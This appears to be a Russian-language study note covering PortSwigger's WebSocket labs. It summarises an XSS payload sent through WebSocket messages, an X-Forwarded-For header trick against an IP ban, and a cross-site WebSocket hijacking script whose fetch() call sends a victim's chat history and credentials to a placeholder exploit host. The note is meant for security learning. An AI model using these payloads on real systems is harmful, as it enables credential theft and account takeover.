---
tags: [portswigger, websockets]
status: reference
note: reference-разбор (не verified-live) — сверить на лабе
updated: 2026-10-27
---

# WebSockets — PortSwigger (все лабы)

> [!info] Связка: [[🧠 Methodology#🔌 WebSockets|чеклист WebSockets]].

- **Manipulating WS messages (XSS)** — чат шлёт сообщение по WS; перехватить в Burp, вставить `<img src=1 onerror=alert(1)>` → stored XSS в саппорт-панели.
- **Manipulating WS handshake** — обойти IP-бан: добавить `X-Forwarded-For` в handshake-запрос; продолжить XSS-инъекцию.
- **Cross-site WebSocket hijacking (CSWSH)** — handshake не проверяет Origin и аутентифицируется только cookie → с exploit-сервера открыть WS к target, слить историю чата (с кредами) себе:
  ```js
  var ws=new WebSocket('wss://TARGET/chat');
  ws.onopen=()=>ws.send('READY');
  ws.onmessage=e=>fetch('//EXPLOIT/?m='+encodeURIComponent(e.data));
  ```
  → в истории логин/пароль жертвы.

> [!tip] Чеклист: authz на каждом WS-сообщении (BOLA), Origin-проверка handshake (CSWSH), инъекции в payload.
